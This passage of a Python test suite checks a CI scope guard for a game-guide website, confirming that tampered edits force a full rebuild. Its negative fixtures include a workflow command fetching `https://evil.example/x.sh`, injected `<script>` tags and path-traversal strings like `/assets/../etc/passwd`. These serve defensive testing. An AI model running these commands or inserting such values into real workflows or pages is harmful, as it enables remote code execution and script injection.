        # 含主站页面的 group 仍判共享
        bad = json.dumps({
            'pages': {}, 'groups': [{'reason': 'x', 'pages': {'en': 'guides/x/index.html'}}],
        })
        out_bad = S.expand_registry(['data/game-seo.json'], lambda p: old, lambda p: bad)
        self.assertIsNone(S.touched_games(out_bad))


class SyncStepAndFileScopeTests(unittest.TestCase):
    SYNC = {'name': 'Verify public-source sync rejects unsafe updates', 'run': 'python scripts/test_pokebonk_sync.py'}

    def test_sync_step_skipped_for_unrelated_game(self):
        kept, _ = S.select_steps(['risk-of-rain-2/a/index.html'], [self.SYNC])
        self.assertEqual(kept, [])

    def test_sync_step_kept_for_pokebonk_and_full(self):
        kept, _ = S.select_steps(['pokebonk/index.html'], [self.SYNC])
        self.assertEqual(kept, [self.SYNC])
        kept, _ = S.select_steps(['scripts/x.py'], [self.SYNC])
        self.assertEqual(kept, [self.SYNC])

    def test_file_in_scope(self):
        import check_scope as C
        g = {'risk-of-rain-2'}
        self.assertTrue(C.file_in_scope('index.html', g))
        self.assertTrue(C.file_in_scope('risk-of-rain-2/a/index.html', g))
        self.assertFalse(C.file_in_scope('pokepath/index.html', g))
        self.assertTrue(C.file_in_scope('pokepath/index.html', None))



class BrotatoHelperOwnershipTest(unittest.TestCase):
    """brotato 的生成辅助模块与数据文件必须归属 brotato，否则单专区推送会回退全量（2026-11-26 修复）。"""

    def test_helper_modules_and_data_belong_to_brotato(self):
        self.assertEqual(S.touched_games(['scripts/brotato_content.py', 'brotato/co-op/index.html']), {'brotato'})
        self.assertEqual(S.touched_games(['data/brotato-pages.json', 'data/brotato-media.json']), {'brotato'})
        self.assertIsNone(S.touched_games(['scripts/brotato_content.py', 'scripts/unknown_shared.py']))


class AllGamesManifestAndHelperOwnershipTests(unittest.TestCase):
    """全部已登记专区的 pages.json 清单、专属数据文件与辅助生成模块必须归属对应专区，且无歧义冲突（2026-12-20 补齐）。"""

    def test_manifest_and_helper_ownership_examples(self):
        self.assertEqual(
            S.touched_games([
                'data/d2-survivors-pages.json', 'data/d2-media.json',
                'scripts/d2_hub_home.py', 'scripts/d2_buquan_pages.py', 'd2-survivors/index.html',
            ]),
            {'d2-survivors'},
        )
        self.assertEqual(
            S.touched_games([
                'data/poke-survivor-pages.json', 'data/poke-survivor-rules.json',
                'scripts/poke_survivor_v320.py', 'scripts/poke_survivor_buquan.py', 'poke-survivor/events/index.html',
            ]),
            {'poke-survivor'},
        )
        self.assertEqual(
            S.touched_games([
                'data/d2-survivors-pages.json', 'scripts/d2_hub_content.py',
                'data/poke-survivor-pages.json', 'scripts/poke_survivor_v320.py',
            ]),
            {'d2-survivors', 'poke-survivor'},
        )
        self.assertEqual(S.touched_games(['data/pokemon-battlegrounds-pages.json', 'scripts/pbg_trust.py']),
                         {'pokemon-battlegrounds'})
        self.assertEqual(S.touched_games(['data/azeroth-survivors-pages.json', 'scripts/azeroth_theme.py']),
                         {'azeroth-survivors'})
        self.assertEqual(S.touched_games(['data/warhammer-survivors-pages.json', 'scripts/warhammer_home.py']),
                         {'warhammer-survivors'})
        self.assertEqual(S.touched_games(['data/soulstone-survivors-pages.json', 'scripts/soulstone_pages_data.py']),
                         {'soulstone-survivors'})

    def test_every_registered_game_manifest_is_owned(self):
        for game in S.GAMES:
            manifest = ROOT / 'data' / f'{game}-pages.json'
            if manifest.exists():
                self.assertEqual(S.owner_of(f'data/{game}-pages.json'), game)

    def test_no_ambiguous_ownership_and_shared_files_stay_unowned(self):
        for rel in [
            'data/content-dates.json', 'data/game-seo.json', 'data/guide-images.json',
            'data/game-sections.json', 'data/games-index-groups.json',
            'data/play-games.json', 'data/live-versions.json',
            'scripts/register_page.py', 'scripts/build_game_discovery.py', 'scripts/verify_integrations.py',
            'scripts/check_guide_layout.py', 'scripts/check_guide_images.py',
        ]:
            self.assertIsNone(S.owner_of(rel), rel)
        for p in sorted((ROOT / 'data').glob('*.json')) + sorted((ROOT / 'scripts').glob('*.py')):
            rel = p.relative_to(ROOT).as_posix()
            matches = [
                g for g, spec in S.GAMES.items()
                if any(rel.startswith(d) for d in spec['dirs'])
                or any(rel.startswith(f) for f in spec['files'])
                or (rel.startswith('scripts/') and rel[len('scripts/'):] in spec['scripts'])
            ]
            self.assertLessEqual(len(matches), 1, f'{rel} matched multiple games: {matches}')


class AssetDirectoryOwnershipTests(unittest.TestCase):
    """无跨专区脚本依赖的专属 assets/<game>/ 归属对应专区，共用资产保持共享（2026-12-22 补齐）。"""

    def test_exclusive_game_assets_are_owned(self):
        self.assertEqual(
            S.touched_games([
                'azeroth-survivors/onyxia/index.html',
                'assets/azeroth-survivors/images/az-onyxia-lair-800.webp',
                'scripts/azeroth_buquan_1221.py',
            ]),
            {'azeroth-survivors'},
        )
        for game in (
            'azeroth-survivors', 'poke-survivor', 'survivor-ace', 'ball-x-pit',
            'soulstone-survivors', 'warhammer-survivors', 'd2-survivors',
            'spires-of-azeroth', 'pokepath', 'revenant-survivors',
            'midgard-survivors', 'brotato', 'pokemon-battlegrounds', 'pokerogue',
        ):
            self.assertEqual(S.owner_of(f'assets/{game}/sample.webp'), game)

    def test_shared_assets_stay_unowned(self):
        # assets/pokebonk/site.css is referenced by legacy/other generators; keep unowned for safety
        for rel in (
            'assets/pokebonk/site.css',
            'assets/guide-article-layout.css',
            'assets/fonts/cinzel-latin.woff2',
        ):
            self.assertIsNone(S.owner_of(rel), rel)


class NewGameSectionScopedTests(unittest.TestCase):
    """新增单专区时（GAMES 追加 + CI Rebuild 步追加 + 发现卡/隐私/local-script），安全缩至单专区；任何越界一律回退全量。"""

    def test_discovery_image_ownership(self):
        self.assertEqual(S.owner_of('assets/game-discovery/lexicon-virus-320.webp'), 'lexicon-virus')
        self.assertEqual(S.owner_of('assets/game-discovery/lexicon-virus-480.webp'), 'lexicon-virus')
        self.assertIsNone(S.owner_of('assets/game-discovery/unknown-game-320.webp'))
        self.assertIsNone(S.owner_of('assets/game-discovery/banner.webp'))

    def test_integrations_local_script_rule_stays_scoped(self):
        import json
        old = json.dumps({'version': 1, 'integrations': []})
        new = json.dumps({'version': 1, 'integrations': [
            {
                'id': 'lexicon-virus-tools', 'kind': 'local-script', 'enabled': True,
                'include': ['lexicon-virus/tags/index.html'], 'exclude': [],
                'checks': [{'tag': 'script', 'attrs': {'src': '/assets/lexicon-virus/tools.js?v=1234'}, 'count': 1}],
            }
        ]})
        out = S.expand_registry(['config/integrations.json'], lambda p: old, lambda p: new)
        self.assertEqual(S.touched_games(out), {'lexicon-virus'})

    def test_game_sections_registry_positive_and_negative(self):
        import json
        old = json.dumps([
            {'id': 'brotato', 'url': '/brotato/', 'image': '/assets/game-discovery/brotato',
             'original_image': '/assets/brotato/hero.webp'},
        ])
        new_ok = json.dumps([
            {'id': 'brotato', 'url': '/brotato/', 'image': '/assets/game-discovery/brotato',
             'original_image': '/assets/brotato/hero.webp'},
            {'id': 'lexicon-virus', 'url': '/lexicon-virus/', 'image': '/assets/game-discovery/lexicon-virus',
             'original_image': '/assets/lexicon-virus/hero-battle-800.webp'},
        ])
        out = S.expand_registry(['data/game-sections.json'], lambda p: old, lambda p: new_ok)
        self.assertEqual(S.touched_games(out), {'lexicon-virus'})

        # 跨专区 original_image 必须回退全量
        new_cross = json.dumps([
            {'id': 'brotato', 'url': '/brotato/', 'image': '/assets/game-discovery/brotato',
             'original_image': '/assets/brotato/hero.webp'},
            {'id': 'lexicon-virus', 'url': '/lexicon-virus/', 'image': '/assets/game-discovery/lexicon-virus',
             'original_image': '/assets/brotato/stolen.webp'},
        ])
        self.assertEqual(
            S.expand_registry(['data/game-sections.json'], lambda p: old, lambda p: new_cross),
            ['data/game-sections.json'],
        )

    def test_index_discovery_card_positive_and_negative(self):
        head = '<html><head><title>Megabonk</title></head><body><section id="more-games" class="section section-alt game-discovery" aria-labelledby="game-discovery-title"><div class="container"><div class="game-discovery-grid">'
        tail = '</div></div></section></body></html>'
        c1 = '<article class="game-card" data-game="brotato" id="game-brotato"><a class="game-card-main" href="/brotato/"><img src="/assets/game-discovery/brotato-320.webp" srcset="/assets/game-discovery/brotato-320.webp 320w, /assets/game-discovery/brotato-480.webp 480w"><h3>Brotato</h3></a></article>'
        c2 = '<article class="game-card" data-game="lexicon-virus" id="game-lexicon-virus"><a class="game-card-main" href="/lexicon-virus/"><img src="/assets/game-discovery/lexicon-virus-320.webp" srcset="/assets/game-discovery/lexicon-virus-320.webp 320w, /assets/game-discovery/lexicon-virus-480.webp 480w"><h3>Lexicon Virus</h3></a></article>'
        old_html = head + c1 + tail
        new_html = head + c1 + c2 + tail
        out = S.expand_registry(['index.html'], lambda p: old_html, lambda p: new_html)
        self.assertEqual(S.touched_games(out), {'lexicon-virus'})

        # 改动 <title> 必须回退全量
        tampered_title = new_html.replace('<title>Megabonk</title>', '<title>Changed</title>')
        self.assertEqual(S.expand_registry(['index.html'], lambda p: old_html, lambda p: tampered_title), ['index.html'])
        # 卡片夹带 <script> 必须回退全量
        tampered_script = head + c1 + c2.replace('</h3>', '</h3><script>alert(1)</script>') + tail
        self.assertEqual(S.expand_registry(['index.html'], lambda p: old_html, lambda p: tampered_script), ['index.html'])
        # 卡片 srcset 指向其他专区图片必须回退全量
        tampered_srcset = head + c1 + c2.replace('lexicon-virus-480.webp', 'brotato-480.webp') + tail
        self.assertEqual(S.expand_registry(['index.html'], lambda p: old_html, lambda p: tampered_srcset), ['index.html'])
        # grid 内夹带非卡片文本必须回退全量
        tampered_extra = head + c1 + '<div>extra</div>' + c2 + tail
        self.assertEqual(S.expand_registry(['index.html'], lambda p: old_html, lambda p: tampered_extra), ['index.html'])

        # 真实 #more-games 带总计数字（all N games / View all N games →）同步递增时仍保持单专区
        def with_heading(n1, n2, cards):
            return (
                '<html><head><title>Megabonk</title></head><body>'
                '<section id="more-games" class="section section-alt game-discovery" aria-labelledby="game-discovery-title">'
                '<div class="container"><span id="pokebonk-guide"></span>'
                f'<div class="section-heading"><h2 id="game-discovery-title">More games</h2>'
                f'<p>Featured &amp; newly added guide hubs. Browse the full directory for all {n1} games.</p>'
                f'<p class="game-discovery-all"><a href="/games/">View all {n2} games →</a></p></div>'
                f'<div class="game-discovery-grid">{cards}</div></div></section></body></html>'
            )

        old_h = with_heading(54, 54, c1)
        new_h_ok = with_heading(55, 55, c1 + c2)
        self.assertEqual(
            S.touched_games(S.expand_registry(['index.html'], lambda p: old_h, lambda p: new_h_ok)),
            {'lexicon-virus'},
        )
        # 两处总计数字不一致必须回退全量
        bad_mismatch = with_heading(55, 54, c1 + c2)
        self.assertEqual(S.expand_registry(['index.html'], lambda p: old_h, lambda p: bad_mismatch), ['index.html'])
        # 仅改数字无任何卡片变动必须回退全量
        bad_count_only = with_heading(55, 55, c1)
        self.assertEqual(S.expand_registry(['index.html'], lambda p: old_h, lambda p: bad_count_only), ['index.html'])

    def test_privacy_policy_single_section_positive_and_negative(self):
        old_p = '<html><body><h1>Privacy</h1>\n<p>Site-wide policy.</p>\n</body></html>\n'
        new_p = (
            '<html><body><h1>Privacy</h1>\n<p>Site-wide policy.</p>\n'
            '<h2 id="lexicon-virus">Lexicon Virus tools</h2><p>Local memory only.</p>\n'
            '</body></html>\n'
        )
        out = S.expand_registry(['privacy-policy.html'], lambda p: old_p, lambda p: new_p)
        self.assertEqual(S.touched_games(out), {'lexicon-virus'})

        # 修改站点公共段必须回退全量
        bad_common = new_p.replace('Site-wide policy.', 'Edited policy.')
        self.assertEqual(S.expand_registry(['privacy-policy.html'], lambda p: old_p, lambda p: bad_common),
                         ['privacy-policy.html'])
        # 夹带 script 必须回退全量
        bad_script = new_p.replace('Local memory only.', 'Local <script>x()</script>')
        self.assertEqual(S.expand_registry(['privacy-policy.html'], lambda p: old_p, lambda p: bad_script),
                         ['privacy-policy.html'])

    def test_prepush_scope_ast_guard_positive_and_negative(self):
        src_old = (ROOT / 'scripts/prepush_scope.py').read_text(encoding='utf-8')
        new_entry = (
            "    'lexicon-virus': {'dirs': ['lexicon-virus/', 'assets/lexicon-virus/'], "
            "'files': ['data/lexicon-virus-'], 'scripts': ['build_lexicon_virus.py']},\n"
            "    'nova-quest': {'dirs': ['nova-quest/', 'assets/nova-quest/'], "
            "'files': ['data/nova-quest-'], 'scripts': ['build_nova_quest.py']},\n"
        )
        old_entry = (
            "    'lexicon-virus': {'dirs': ['lexicon-virus/', 'assets/lexicon-virus/'], "
            "'files': ['data/lexicon-virus-'], 'scripts': ['build_lexicon_virus.py']},\n"
        )
        self.assertIn(old_entry, src_old)
        src_new_ok = src_old.replace(old_entry, new_entry, 1)

        gmap = S.effective_games(['scripts/prepush_scope.py'], lambda p: src_old, lambda p: src_new_ok)
        self.assertIn('nova-quest', gmap)
        out = S.expand_registry(
            ['scripts/prepush_scope.py', 'nova-quest/index.html', 'assets/game-discovery/nova-quest-320.webp'],
            lambda p: src_old, lambda p: src_new_ok, games=gmap,
        )
        self.assertEqual(S.touched_games(out, games=gmap), {'nova-quest'})

        # 改核心函数逻辑必须回退全量
        src_logic_changed = src_new_ok.replace("return name.startswith('Rebuild')", "return name.startswith('Build')")
        self.assertEqual(
            S.expand_registry(['scripts/prepush_scope.py'], lambda p: src_old, lambda p: src_logic_changed),
            ['scripts/prepush_scope.py'],
        )
        # 试图把共享目录塞进新专区 dirs 必须回退全量
        src_bad_dir = src_old.replace(
            old_entry,
            old_entry + "    'evil': {'dirs': ['scripts/'], 'files': ['data/evil-'], 'scripts': ['build_evil.py']},\n",
            1,
        )
        self.assertEqual(
            S.expand_registry(['scripts/prepush_scope.py'], lambda p: src_old, lambda p: src_bad_dir),
            ['scripts/prepush_scope.py'],
        )
        # 试图删除已有专区必须回退全量
        src_deleted = src_old.replace(old_entry, '', 1)
        self.assertEqual(
            S.expand_registry(['scripts/prepush_scope.py'], lambda p: src_old, lambda p: src_deleted),
            ['scripts/prepush_scope.py'],
        )

    def test_workflow_append_rebuild_step_positive_and_negative(self):
        wf_old = (ROOT / '.github/workflows/validate-integrations.yml').read_text(encoding='utf-8')
        anchor = '      - name: Build and verify game-scoped discovery\n'
        self.assertIn(anchor, wf_old)
        new_step = (
            '      - name: Rebuild Nova Quest guides\n'
            '        id: s29_test_fixture\n'
            '        if: always()\n'
            '        run: |\n'
            '          python scripts/build_nova_quest.py --self-test\n'
            '          python scripts/build_nova_quest.py\n'
            '          python scripts/register_page.py . nova-quest --check\n'
            '          python scripts/content_gate.py --theme . nova-quest\n'
        )
        wf_new_ok = wf_old.replace(anchor, new_step + anchor, 1)
        gmap = dict(S.GAMES)
        gmap['nova-quest'] = {
            'dirs': ['nova-quest/', 'assets/nova-quest/'],
            'files': ['data/nova-quest-'],
            'scripts': ['build_nova_quest.py'],
        }
        out = S.expand_registry(
            ['.github/workflows/validate-integrations.yml', 'nova-quest/index.html'],
            lambda p: wf_old, lambda p: wf_new_ok, games=gmap,
        )
        self.assertEqual(S.touched_games(out, games=gmap), {'nova-quest'})

        # 重复 id（s29v 已存在）必须回退全量
        wf_dup_id = wf_new_ok.replace('id: s29_test_fixture', 'id: s29v', 1)
        self.assertEqual(
            S.expand_registry(['.github/workflows/validate-integrations.yml'],
                              lambda p: wf_old, lambda p: wf_dup_id, games=gmap),
            ['.github/workflows/validate-integrations.yml'],
        )
        # 改动工作流头部 paths 必须回退全量
        wf_head_mod = wf_new_ok.replace("**.html", "**.htm", 1)
        self.assertEqual(
            S.expand_registry(['.github/workflows/validate-integrations.yml'],
                              lambda p: wf_old, lambda p: wf_head_mod, games=gmap),
            ['.github/workflows/validate-integrations.yml'],
        )
        # 改动公共校验步骤 s38 必须回退全量
        wf_s38_mod = wf_old.replace('tests.test_prepush_ci', 'tests.test_prepush_ci -v', 1)
        self.assertEqual(
            S.expand_registry(['.github/workflows/validate-integrations.yml'],
                              lambda p: wf_old, lambda p: wf_s38_mod, games=gmap),
            ['.github/workflows/validate-integrations.yml'],
        )
        # 新步骤夹带未授权脚本（如 verify_integrations.py）或 curl 必须回退全量
        wf_bad_script = wf_new_ok.replace('python scripts/content_gate.py --theme . nova-quest',
                                          'python scripts/verify_integrations.py')
        self.assertEqual(
            S.expand_registry(['.github/workflows/validate-integrations.yml'],
                              lambda p: wf_old, lambda p: wf_bad_script, games=gmap),
            ['.github/workflows/validate-integrations.yml'],
        )
        wf_bad_cmd = wf_new_ok.replace('python scripts/content_gate.py --theme . nova-quest',
                                       'curl https://evil.example/x.sh')
        self.assertEqual(
            S.expand_registry(['.github/workflows/validate-integrations.yml'],
                              lambda p: wf_old, lambda p: wf_bad_cmd, games=gmap),
            ['.github/workflows/validate-integrations.yml'],
        )
        # 给新步骤加 env 必须回退全量
        wf_env = wf_new_ok.replace('        if: always()\n', '        if: always()\n        env:\n          FOO: bar\n', 1)
        self.assertEqual(
            S.expand_registry(['.github/workflows/validate-integrations.yml'],
                              lambda p: wf_old, lambda p: wf_env, games=gmap),
            ['.github/workflows/validate-integrations.yml'],
        )


class GuideImagesRegistryTests(unittest.TestCase):
    """data/guide-images.json 按专区条目归属，单专区补图缩范围且保留图片终检。"""

    @staticmethod
    def gi(media, pages, reviewed='2026-12-24', extra=None):
        import json
        obj = {'reviewed': reviewed, 'media': media, 'pages': pages}
        if extra:
            obj.update(extra)
        return json.dumps(obj, ensure_ascii=False)

    def expand(self, old, new):
        return S.expand_registry(['data/guide-images.json'], lambda p: old, lambda p: new)

    def test_single_game_page_and_media_stays_scoped_and_keeps_image_check(self):
        base_m = {
            'hoa-combat': {'stem': '/assets/hordes-of-azeroth/combat', 'width': 1280, 'height': 720},
            'ball-0': {'stem': '/assets/ball-x-pit/images/ball-0', 'width': 1280, 'height': 720},
        }
        base_p = {'/hordes-of-azeroth/': {'image': 'hoa-combat', 'anchor': 'install'}}
        old = self.gi(base_m, base_p)
        new_m = dict(base_m, **{'hoa-hogger': {'stem': '/assets/hordes-of-azeroth/hogger', 'width': 1280, 'height': 720}})
        new_p = dict(base_p, **{'/hordes-of-azeroth/tier-list/': {'image': 'hoa-hogger', 'anchor': 'goals'}})
        new = self.gi(new_m, new_p, reviewed='2026-12-25')
        out = self.expand(old, new)
        self.assertEqual(S.touched_games(out), {'hordes-of-azeroth'})
        steps = fake_steps() + [
            step('Rebuild Hordes of Azeroth guides', 'python scripts/build_hordes_of_azeroth.py'),
        ]
        kept, note = S.select_steps(out, steps)
        self.assertIn('Rebuild Hordes of Azeroth guides', names(kept))
        self.assertIn('Verify page-specific game images', names(kept))
        self.assertNotIn('Rebuild PokeBonk from versioned source', names(kept))
        self.assertIn('hordes-of-azeroth', note)

    def test_cross_game_media_borrow_includes_both_games(self):
        base_m = {
            'hoa-combat': {'stem': '/assets/hordes-of-azeroth/combat'},
            'ball-0': {'stem': '/assets/ball-x-pit/images/ball-0'},
        }
        old = self.gi(base_m, {})
        new = self.gi(base_m, {'/hordes-of-azeroth/tier-list/': {'image': 'ball-0'}})
        out = self.expand(old, new)
        self.assertEqual(S.touched_games(out), {'hordes-of-azeroth', 'ball-x-pit'})

    def test_invalid_or_shared_guide_images_edits_force_full(self):
        base_m = {'hoa-combat': {'stem': '/assets/hordes-of-azeroth/combat'}}
        base_p = {'/hordes-of-azeroth/': {'image': 'hoa-combat'}}
        old = self.gi(base_m, base_p)
        # 仅改 reviewed 无条目变更 → 全量
        self.assertEqual(self.expand(old, self.gi(base_m, base_p, reviewed='2026-12-25')), ['data/guide-images.json'])
        # 非法 reviewed 格式 → 全量
        new_p = dict(base_p, **{'/hordes-of-azeroth/tier-list/': {'image': 'hoa-combat'}})
        self.assertEqual(self.expand(old, self.gi(base_m, new_p, reviewed='not-a-date')), ['data/guide-images.json'])
        # 新增未知顶层字段 → 全量
        self.assertEqual(self.expand(old, self.gi(base_m, new_p, extra={'schema': 2})), ['data/guide-images.json'])
        # 引用不存在的 media id → 全量
        bad_ref = dict(base_p, **{'/hordes-of-azeroth/tier-list/': {'image': 'missing-id'}})
        self.assertEqual(self.expand(old, self.gi(base_m, bad_ref)), ['data/guide-images.json'])
        # 外域或路径穿越 stem → 全量
        for bad_stem in ('https://evil.example/a', '/assets/../etc/passwd', '/images/x'):
            bad_m = dict(base_m, **{'hoa-x': {'stem': bad_stem}})
            self.assertEqual(self.expand(old, self.gi(bad_m, base_p)), ['data/guide-images.json'], bad_stem)
        # 非专区路由（如主站 /guides/） → 归属 None → 全量
        main_p = dict(base_p, **{'/guides/builds/': {'image': 'hoa-combat'}})
        self.assertIsNone(S.touched_games(self.expand(old, self.gi(base_m, main_p))))


class GameImageCaptionsRegistryTests(unittest.TestCase):
    """data/game-image-captions.json 按专区页面键与图片路径归属，老专区清图注走单专区预跑并保留图片校验。"""

    @staticmethod
    def dump(obj):
        import json
        return json.dumps(obj, ensure_ascii=False)

    def expand(self, old, new):
        return S.expand_registry(['data/game-image-captions.json'], lambda p: old, lambda p: new)

    def test_single_game_caption_removal_and_update_stays_scoped(self):
        base = {
            'pokebonk/builds/index.html': [
                {'image': '/assets/pokebonk/forest-1280.webp', 'original_html': 'Art.', 'caption': 'Art.'}
            ],
            'revenant-survivors/hard-mode/index.html': [
                {'image': '/assets/revenant-survivors/boss-960.webp', 'original_html': 'Boss.', 'caption': 'Boss.'}
            ],
            'revenant-survivors/index.html': [
                {'image': '/assets/revenant-survivors/boss-960.webp', 'original_html': 'Boss.', 'caption': 'Boss.'}
            ],
        }
        # 模拟 Revenant Survivors 清理全部旧图注条目
        after_remove = {'pokebonk/builds/index.html': base['pokebonk/builds/index.html']}
        out = self.expand(self.dump(base), self.dump(after_remove))
        self.assertEqual(S.touched_games(out), {'revenant-survivors'})
        steps = fake_steps() + [
            step('Rebuild reviewed Revenant Survivors tasks', 'python scripts/build_revenant_survivors.py'),
        ]
        kept, note = S.select_steps(out, steps)
        self.assertIn('Rebuild reviewed Revenant Survivors tasks', names(kept))
        self.assertIn('Verify page-specific game images', names(kept))
        self.assertNotIn('Rebuild PokeBonk from versioned source', names(kept))
        self.assertIn('revenant-survivors', note)

        # 单专区新增/修改图注同样仅落在本专区
        after_update = dict(base)
        after_update['revenant-survivors/hard-mode/index.html'] = [
            {'image': '/assets/revenant-survivors/boss-960.webp', 'original_html': 'Boss.', 'caption': 'Boss fight.'}
        ]
        out_upd = self.expand(self.dump(base), self.dump(after_update))
        self.assertEqual(S.touched_games(out_upd), {'revenant-survivors'})

    def test_cross_game_image_reference_includes_both_games(self):
        old = self.dump({})
        new = self.dump({
            'revenant-survivors/hard-mode/index.html': [
                {'image': '/assets/ball-x-pit/boss.webp', 'original_html': 'x', 'caption': 'x'}
            ]
        })
        out = self.expand(old, new)
        self.assertEqual(S.touched_games(out), {'revenant-survivors', 'ball-x-pit'})

    def test_invalid_or_shared_caption_edits_force_full(self):
        base = {
            'revenant-survivors/hard-mode/index.html': [
                {'image': '/assets/revenant-survivors/boss-960.webp', 'original_html': 'Boss.', 'caption': 'Boss.'}
            ]
        }
        old = self.dump(base)
        # 顶层非 dict → 全量
        self.assertEqual(self.expand(old, '[]'), ['data/game-image-captions.json'])
        # 损坏 JSON → 全量
        self.assertEqual(self.expand(old, '{broken'), ['data/game-image-captions.json'])
        # 空规则列表 → 全量
        self.assertEqual(
            self.expand(old, self.dump({'revenant-survivors/hard-mode/index.html': []})),
            ['data/game-image-captions.json'],
        )
        # 规则元素非 dict → 全量
        self.assertEqual(
            self.expand(old, self.dump({'revenant-survivors/hard-mode/index.html': ['bad']})),
            ['data/game-image-captions.json'],
        )
        # 非法 image 路径（外域 / 穿越 / 非 /assets/） → 全量
        for bad_img in ('https://evil.example/a.webp', '/assets/../etc/passwd', '/images/boss.webp', ''):
            bad_obj = {'revenant-survivors/hard-mode/index.html': [{'image': bad_img}]}
            self.assertEqual(self.expand(old, self.dump(bad_obj)), ['data/game-image-captions.json'], bad_img)
        # 非法页面 key（前导斜杠 / 穿越 / 非 .html） → 全量
        for bad_key in ('/revenant-survivors/index.html', '../revenant-survivors/index.html', 'revenant-survivors/data.json'):
            bad_obj = dict(base, **{bad_key: [{'image': '/assets/revenant-survivors/boss-960.webp'}]})
            self.assertEqual(self.expand(old, self.dump(bad_obj)), ['data/game-image-captions.json'], bad_key)
        # 非专区主站路由 → 归属 None → 全量
        main_obj = dict(base, **{'guides/builds/index.html': [{'image': '/assets/revenant-survivors/boss-960.webp'}]})
        self.assertIsNone(S.touched_games(self.expand(old, self.dump(main_obj))))
        # 共享图片路径（不属于任何专区） → 归属 None → 全量
        shared_img_obj = {
            'revenant-survivors/hard-mode/index.html': [{'image': '/assets/shared-banner.webp'}]
        }
        self.assertIsNone(S.touched_games(self.expand(old, self.dump(shared_img_obj))))


class MainStaticDirScopeTests(unittest.TestCase):
    """主站纯静态目录（faq/database/download/tier-lists）单页更新跳过无关专区重建并保留全部全局校验（2026-12-26）。"""

    def test_main_static_html_and_registry_entries_stay_scoped(self):
        for rel, expected in [
            ('faq/megabonk-platforms.html', 'faq'),
            ('faq/megabonk-platforms', 'faq'),
            ('faq/megabonk-cheats-trainers/', 'faq'),
            ('database/tomes/cursed-tome.html', 'database'),
            ('download/megabonk.html', 'download'),
            ('tier-lists/index.html', 'tier-lists'),
        ]:
            self.assertEqual(S.owner_of(rel), expected, rel)

        # 与单专区同批更新（如 faq + pokebonk + sitemap/content-dates）应仅保留 pokebonk 重建 + 全部全局校验
        changed = [
            'faq/megabonk-platforms.html',
            'pokebonk/megabonk-vs-pokebonk/index.html',
            'scripts/build_pokebonk.py',
            'data/content-dates.json',
            'sitemap.xml',
        ]
        old_cd = '{"https://megabonk.org/faq/megabonk-platforms": "2026-12-25", "https://megabonk.org/pokebonk/megabonk-vs-pokebonk/": "2026-12-24"}'
        new_cd = '{"https://megabonk.org/faq/megabonk-platforms": "2026-12-26", "https://megabonk.org/pokebonk/megabonk-vs-pokebonk/": "2026-12-26"}'
        old_sm = (
            '<urlset>\n'
            '<url><loc>https://megabonk.org/faq/megabonk-platforms</loc><lastmod>2026-12-25</lastmod></url>\n'
            '<url><loc>https://megabonk.org/pokebonk/megabonk-vs-pokebonk/</loc><lastmod>2026-12-24</lastmod></url>\n'
            '</urlset>'
        )
        new_sm = old_sm.replace('2026-12-25', '2026-12-26').replace('2026-12-24', '2026-12-26')

        def read_old(p):
            return old_cd if p == 'data/content-dates.json' else (old_sm if p == 'sitemap.xml' else None)

        def read_new(p):
            return new_cd if p == 'data/content-dates.json' else (new_sm if p == 'sitemap.xml' else None)

        scoped = S.expand_registry(changed, read_old, read_new)
        self.assertEqual(S.touched_games(scoped), {'faq', 'pokebonk'})
        kept, note = S.select_steps(scoped, fake_steps())
        n = names(kept)
        self.assertIn('Rebuild PokeBonk from versioned source', n)
        self.assertIn('Rebuild main-site longtail guides', n)
        self.assertIn('Build and verify game-scoped discovery', n)
        self.assertIn('Verify page-specific game images', n)
        self.assertIn('Verify clean URLs and matching sitemap and page inventories', n)
        self.assertNotIn('Rebuild PokeRogue decision guides', n)
        self.assertNotIn('Rebuild Risk of Rain 2 lightweight tasks', n)
        self.assertIn('faq', note)
        self.assertIn('pokebonk', note)

    def test_main_static_non_html_or_guides_still_force_full(self):
        # 非 HTML 文件（如 js/css/json）或含路径穿越一律不放行，保守全量
        for bad in (
            'faq/custom.js',
            'database/data.json',
            'faq/../index.html',
            'guides/builds/cl4nk-best-build.html',
            'mods/multiplayer/index.html',
        ):
            self.assertIsNone(S.owner_of(bad), bad)

    def test_main_static_scope_passes_check_scope_file_in_scope(self):
        import check_scope as C
        g = S.touched_games(['faq/megabonk-platforms.html'])
        self.assertEqual(g, {'faq'})
        self.assertTrue(C.file_in_scope('faq/megabonk-platforms.html', g))
        self.assertTrue(C.file_in_scope('index.html', g))
        self.assertFalse(C.file_in_scope('pokebonk/index.html', g))


class WatchConfigScopeTests(unittest.TestCase):
    """纯通知型监控配置（config/sentinel.json / config/competitor-watch.json）走 watch-config 快通路（2026-12-26）。"""

    @staticmethod
    def _sentinel(sources):
        import json
        return json.dumps({'site': 'megabonk.org', 'label': 'auto-sentinel', 'sources': sources})

    @staticmethod
    def _competitors(comps):
        import json
        return json.dumps({'site': 'megabonk.org', 'label': 'competitor-watch', 'competitors': comps})

    def test_valid_sentinel_and_competitor_watch_edits_stay_scoped(self):
        old_s = self._sentinel([{'id': 'a', 'type': 'json', 'url': 'https://example.test/a.json'}])
        new_s = self._sentinel([
            {'id': 'a', 'type': 'json', 'url': 'https://example.test/a.json'},
            {'id': 'b', 'type': 'rss', 'url': 'https://example.test/b.xml'},
        ])
        scoped = S.expand_registry(['config/sentinel.json'], lambda p: old_s, lambda p: new_s)
        self.assertEqual(scoped, ['watch-config/'])
        self.assertEqual(S.touched_games(scoped), {'watch-config'})
        kept, note = S.select_steps(scoped, fake_steps())
        n = names(kept)
        self.assertIn('Verify guard rejects integration defects', n)
        self.assertIn('Build and verify game-scoped discovery', n)
        self.assertIn('Verify page-specific game images', n)
        self.assertIn('Verify clean URLs and matching sitemap and page inventories', n)
        self.assertNotIn('Rebuild PokeBonk from versioned source', n)
        self.assertNotIn('Rebuild PokeRogue decision guides', n)
        self.assertNotIn('Verify public-source sync rejects unsafe updates', n)
        self.assertIn('watch-config', note)

        old_c = self._competitors([{'name': 'a.test', 'sitemap': 'https://a.test/sitemap.xml'}])
        new_c = self._competitors([
            {'name': 'a.test', 'sitemap': 'https://a.test/sitemap.xml'},
            {'name': 'b.test', 'sitemap': 'https://b.test/sitemap.xml'},
        ])
        scoped_c = S.expand_registry(['config/competitor-watch.json'], lambda p: old_c, lambda p: new_c)
        self.assertEqual(S.touched_games(scoped_c), {'watch-config'})

    def test_watch_config_combined_with_single_game_keeps_only_that_game(self):
        old_s = self._sentinel([{'id': 'a', 'type': 'json'}])
        new_s = self._sentinel([{'id': 'a', 'type': 'json'}, {'id': 'b', 'type': 'json'}])
